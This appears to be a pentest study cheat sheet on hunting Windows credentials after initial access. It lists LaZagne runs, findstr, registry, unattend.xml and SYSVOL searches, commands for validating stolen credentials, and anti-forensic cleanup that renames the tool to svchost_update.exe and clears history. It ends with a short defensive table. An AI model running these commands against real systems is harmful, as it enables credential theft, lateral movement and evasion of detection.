

> [!TLDR]
> **WHEN:** You have gained initial access and need to find plaintext passwords, hashes, or API keys for lateral movement or privilege escalation.
>
> **FLOW:** ASSESS CONTEXT → AUTOMATED EXTRACTION (LaZagne) → MANUAL SEARCH (`findstr`/PowerShell) → REGISTRY/SHARES → VALIDATE
>
> **PRIMARY CHECKS:** `LaZagne.exe`, `findstr`, `reg query`, `cmdkey /list`
>
> **GOAL:** Systematically uncover stored credentials in applications, configuration files, memory, and the registry based on the target's role.

---

## 🎯 OBJECTIVE

Execute a context-driven post-exploitation search to locate hardcoded or cached credentials. By understanding the system's purpose (e.g., Dev workstation, IT Admin laptop, Server), you can prioritize high-yield locations and avoid noisy, unfocused searching.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# LaZagne (Comprehensive credential extraction)
.\LaZagne.exe all -vv
.\LaZagne.exe sysadmin -vv   # WinSCP, PuTTY, FileZilla
.\LaZagne.exe browsers -vv   # Chrome, Firefox, Edge
```

## Manual

### Context Assessment

```cmd
# Identify system role and installed software
wmic product get name
net start
netstat -ano | findstr LISTENING

# Check current user context and history
whoami /all
cmdkey /list
```

> [!CHECK]  
> **Look for:**
> - **Dev Machines:** `.git` folders, `web.config`, `appsettings.json`, `.env` files.
> - **IT/Admin Machines:** WinSCP/PuTTY registry keys, RDP connection histories, network diagrams.
> - **Servers:** `unattend.xml`, service account configs, database connection strings.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL ACCESS GAINED
                          │
                          ▼
                 Assess System Role
                 (Dev / Admin / Server)
                          │
                          ▼
                 Run LaZagne (All or Targeted)
                          │
                          ▼
                 Credentials Found?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Validate & Use  Manual `findstr` Search
                              (Passwords, API keys)
                                    │
                                    ▼
                              Check Registry
                              (WinSCP, PuTTY, VNC)
                                    │
                                    ▼
                              Check Network Shares
                              (SYSVOL, IT$)
                                    │
                                    ▼
                              Validate & Use
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated Extraction (LaZagne)

> [!WHEN]  
> You need a broad sweep of common applications and Windows credential stores.

### EXPLOIT
```cmd
# Run all modules (verbose)
LaZagne.exe all -vv -oN lazagne_results.txt

# Target specific high-yield modules
LaZagne.exe sysadmin
LaZagne.exe browsers
LaZagne.exe windows
```

### VERIFY
Review `lazagne_results.txt` for `[+] Password found !!!` entries.

---

## Attack Vector 2 — Manual Pattern Matching (`findstr`)

> [!WHEN]  
> Automated tools are blocked by AV, or you are hunting for specific config files.

### EXPLOIT
```cmd
# Search current directory and subdirectories for common keywords
findstr /SIM /C:"password" /C:"passwd" /C:"pwd" /C:"api_key" *.txt *.xml *.config *.ps1 *.json

# Search for database connection strings
findstr /SIM /C:"connectionString" /C:"server=" /C:"uid=" *.config *.xml

# Search entire C: drive (Noisy, use cautiously)
findstr /S /I /C:"password" C:\*.txt C:\*.xml C:\*.config 2>nul
```

---

## Attack Vector 3 — Registry & Configuration Hunting

> [!WHEN]  
> Target uses specific administrative tools that store credentials in the registry or AppData.

### EXPLOIT
```cmd
# Windows Autologon
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# PuTTY Saved Sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

# WinSCP Sessions
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s

# FileZilla Config
type "%APPDATA%\FileZilla\recentservers.xml"
type "%APPDATA%\FileZilla\sitemanager.xml"

# Unattend.xml (Windows Deployment)
findstr /I "password" C:\Windows\Panther\unattend.xml
findstr /I "password" C:\Windows\System32\sysprep\unattend.xml
```

---

## Attack Vector 4 — Network Shares & GPO

> [!WHEN]  
> The machine is domain-joined, and you suspect legacy Group Policy Preferences (GPP) or IT share misconfigurations.

### EXPLOIT
```cmd
# Search SYSVOL for deprecated GPP cpassword
findstr /S /I "cpassword" \\domain.local\sysvol\domain.local\*.xml

# Enumerate accessible shares
net view \\domain-controller
net use * \\fileserver\IT$

# Search accessible shares for credentials
findstr /S /I "password" \\fileserver\shared\*.txt \\fileserver\shared\*.xlsx
```

---

# 🧪 04 — VERIFICATION

After discovering credentials, **validate them immediately** before moving on.

```cmd
# Test SMB access
net use \\target\share /user:DOMAIN\username password

# Test SSH (if OpenSSH client is installed)
ssh username@target_ip

# Test Database access
sqlcmd -S server_name -U username -P password -Q "SELECT @@VERSION"

# Test WinRM/PSRemoting
Enter-PSSession -ComputerName target -Credential (New-Object System.Management.Automation.PSCredential("username", (ConvertTo-SecureString "password" -AsPlainText -Force)))
```

> [!SUCCESS]  
> Connection is established, confirming the credentials are valid and active.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Dropping credential harvesting tools is highly detectable. Obfuscate and clean up thoroughly.

### Action
```cmd
# Rename LaZagne before execution (basic AV evasion)
ren LaZagne.exe svchost_update.exe

# Delete dropped tools and output files
del C:\temp\svchost_update.exe
del C:\temp\lazagne_results.txt

# Clear PowerShell command history
Remove-Item (Get-PSReadlineOption).HistorySavePath

# Clear cmd.exe history (if applicable)
doskey /reinstall
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CREDENTIAL HUNTING
│
├── Assess Context (Dev vs Admin vs Server)
├── Automated Sweep (LaZagne)
├── Manual Search (findstr / PowerShell)
├── Registry & AppData (WinSCP, PuTTY, Unattend)
├── Domain Shares (SYSVOL cpassword)
└── Validate Immediately (net use / ssh / sqlcmd)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|LaZagne All|`LaZagne.exe all -vv`|
|Findstr Keywords|`findstr /SIM /C:"password" /C:"api_key" *.txt *.xml *.config`|
|Findstr Recursive|`findstr /S /I "cpassword" \\domain\sysvol\*.xml`|
|Autologon Check|`reg query "HKLM\...\Winlogon"`|
|PuTTY Sessions|`reg query "HKCU\...\PuTTY\Sessions" /s`|
|List Cached Creds|`cmdkey /list`|
|Test SMB Creds|`net use \\IP\share /user:domain\user pass`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|LaZagne Execution|Process creation of known hashes/names|EDR behavioral blocking; AppLocker/WDAC|
|`findstr` Sweeps|High volume of file read events|Audit sensitive directories; Restrict user read access|
|Registry Access|Event ID 4663 (Registry key access)|Monitor access to WinSCP/PuTTY registry keys|
|GPP cpassword|N/A (Legacy)|Microsoft patched this in 2014; ensure MS14-025 is applied|
|Unattend.xml|File access to `C:\Windows\Panther`|Delete `unattend.xml` after deployment completes|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Context is king.** A developer's machine holds API keys and GitHub tokens; an admin's machine holds RDP history and WinSCP sessions. Don't just run tools blindly—think about where *you* would hide a password on that specific system.

> [!TLDR]  
> **1. Assess Role → 2. Run LaZagne → 3. `findstr` for configs → 4. Check Registry/Shares → 5. Validate Immediately.**

---

